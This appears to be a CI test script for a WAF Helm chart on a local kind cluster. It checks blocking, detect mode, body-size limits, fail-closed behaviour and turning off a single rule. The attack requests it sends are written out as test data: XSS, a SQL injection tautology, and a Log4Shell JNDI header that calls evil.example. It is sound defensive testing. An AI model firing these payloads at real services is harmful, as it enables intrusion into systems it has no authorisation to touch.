#!/usr/bin/env bash
# waf-stack gate, on the current kind cluster, in front of the catalog's go-httpbin. Passes when:
#   - every image is a QuenchWorks build,
#   - clean requests reach the app; attacks in the query, a form body, JSON and a header get 403,
#   - an attack at the end of a 40 KB form is found, and a request that is too big to check gets 413, chunked too,
#   - "detect" lets attacks through and logs the rule, and "block" is back with helm upgrade alone,
#   - without the firewall agent requests get 500, and with onError=allow they pass,
#   - the README's example switches off one rule and no other,
#   - it blocks again after new pods.
set -euo pipefail
ctx="$(kubectl config current-context)"
case "$ctx" in kind-*) ;; *) echo "refusing to run against context $ctx"; exit 1 ;; esac
chart=quench/waf-stack
fail() { echo "::error::$1"; kubectl logs -l app.kubernetes.io/name=haproxy --tail=15 || true; exit 1; }
w="$(mktemp -d)"; pf=""
trap '[ -z "$pf" ] || kill "$pf" 2>/dev/null || true; rm -r "$w"' EXIT

if [ -z "${SKIP_INSTALL:-}" ]; then
  helm dependency build "$chart" >/dev/null
  helm install web "oci://ghcr.io/quenchworks/charts/go-httpbin" --version 1.0.2026121400 --wait --timeout 5m >/dev/null
  helm install rtest "$chart" -f "$chart/ci/default-values.yaml" --wait --timeout 10m >/dev/null
fi
imgs="$(kubectl get pods -o jsonpath='{range .items[*]}{range .spec.containers[*]}{.image}{"\n"}{end}{end}' | sort -u)"
echo "$imgs"
if grep -v '^ghcr.io/quenchworks/images/[a-z0-9-]*@sha256:' <<<"$imgs"; then fail "image not from QuenchWorks"; fi

B=http://127.0.0.1:18080
code() { curl -s -o /dev/null -w '%{http_code}' --max-time 20 "$@" || true; }
want() { # <status> <what> <curl args...>
  local s="$1" what="$2" c; shift 2; c="$(code "$@")"
  [ "$c" = "$s" ] || fail "$what: $c, want $s"
}
forward() {
  [ -z "$pf" ] || { kill "$pf" 2>/dev/null; wait "$pf" 2>/dev/null; } || true
  kubectl rollout status deployment/rtest-haproxy --timeout=180s >/dev/null
  kubectl port-forward svc/rtest-haproxy 18080:8080 >/dev/null 2>&1 & pf=$!
  for _ in $(seq 60); do [ "$(code "$B/get?hello=world")" = "$1" ] && return; sleep 2; done
  fail "a clean request: $(code "$B/get?hello=world"), want $1"
}
xss='q=%3Cscript%3Ealert(1)%3C%2Fscript%3E' sqli="id=1%27%20OR%20%271%27%3D%271%27%20--%20"
attacks() { # <status>
  want "$1" "XSS in the query" "$B/get?$xss"
  want "$1" "SQL injection in the query" "$B/get?$sqli"
  want "$1" "SQL injection in a form" -d "$sqli" "$B/post"
  want "$1" "XSS in JSON" -H 'Content-Type: application/json' -d '{"q":"<script>alert(1)</script>"}' "$B/post"
  want "$1" "Log4Shell in a header" -H 'X-Api: ${jndi:ldap://evil.example/a}' "$B/get"
}
big() { { head -c "$1" /dev/zero | tr '\0' a | sed 's/^/pad=/'; printf '&%s' "$sqli"; } > "$w/big"; }

forward 200
[ "$(curl -fsS -d name=mona "$B/post" | jq -r '.form.name | if type == "array" then .[0] else . end')" = mona ] || fail "a clean form did not reach the app"
want 200 "a clean JSON body" -H 'Content-Type: application/json' -d '{"title":"Lunch at 12, bring 3 friends"}' "$B/post"
attacks 403
big 40000; want 403 "an attack at the end of a 40 KB form" --data-binary "@$w/big" "$B/post"
want 403 "the same, chunked" -H 'Transfer-Encoding: chunked' --data-binary "@$w/big" "$B/post"
big 200000; want 413 "a form of 200 KB" --data-binary "@$w/big" "$B/post"
want 413 "the same, chunked" -H 'Transfer-Encoding: chunked' --data-binary "@$w/big" "$B/post"
# headers take room from the body: many of them must not push an attack out of sight
many=(); for i in $(seq 80); do many+=(-H "X-Pad-$i: $(printf 'b%.0s' {1..150})"); done
for size in 30000 44000 200000; do
  big "$size"; c="$(code "${many[@]}" -H 'Transfer-Encoding: chunked' --data-binary "@$w/big" "$B/post")"
  case "$c" in 403 | 413) ;; *) fail "an attack behind 80 headers and $size bytes: $c" ;; esac
done
echo "block: clean requests pass, attacks get 403"

no_agent() {
  kubectl scale deployment/rtest-coraza-spoa --replicas=0 >/dev/null
  kubectl wait --for=delete pod -l app.kubernetes.io/name=coraza-spoa --timeout=120s >/dev/null
}
upgrade() { helm upgrade rtest "$chart" -f "$chart/ci/default-values.yaml" --wait --timeout 10m "$@" >/dev/null; }
upgrade --set global.waf.mode=detect
forward 200; attacks 200
want 200 "a form of 200 KB in detect mode" --data-binary "@$w/big" "$B/post"
kubectl logs -l app.kubernetes.io/name=haproxy --tail=-1 | grep 'waf=deny rules=[0-9,]*942100' >/dev/null || fail "detect mode did not log the rule"
echo "detect: attacks pass and are logged with their rules"

upgrade; forward 200; attacks 403
no_agent
forward 500; attacks 500
echo "no agent: requests are refused"
upgrade --set global.waf.onError=allow; no_agent; forward 200
echo "no agent, onError=allow: requests pass"
upgrade --set global.waf.largeRequests=allow; forward 200
want 200 "a form of 200 KB with largeRequests=allow" --data-binary "@$w/big" "$B/post"

# the README's way to switch off a rule, taken from the README
sed -n '/^coraza-spoa:$/,/^```$/p' "$chart/README.md" | grep -v '^```$' > "$w/rule.yaml"
grep -q 'SecRuleRemoveById 942100' "$w/rule.yaml" || fail "no rule example in the README"
upgrade -f "$w/rule.yaml"; forward 200
want 200 "SQL injection with its rule off" "$B/get?$sqli"
want 403 "XSS with another rule off" "$B/get?$xss"
echo "a rule can be switched off"

upgrade; forward 200; attacks 403
kubectl delete pod -l app.kubernetes.io/instance=rtest --wait >/dev/null
kubectl rollout status deployment/rtest-coraza-spoa --timeout=300s >/dev/null
forward 200; attacks 403
echo "waf-stack: blocks attacks, logs them in detect mode, refuses without the agent, works after new pods: ok"
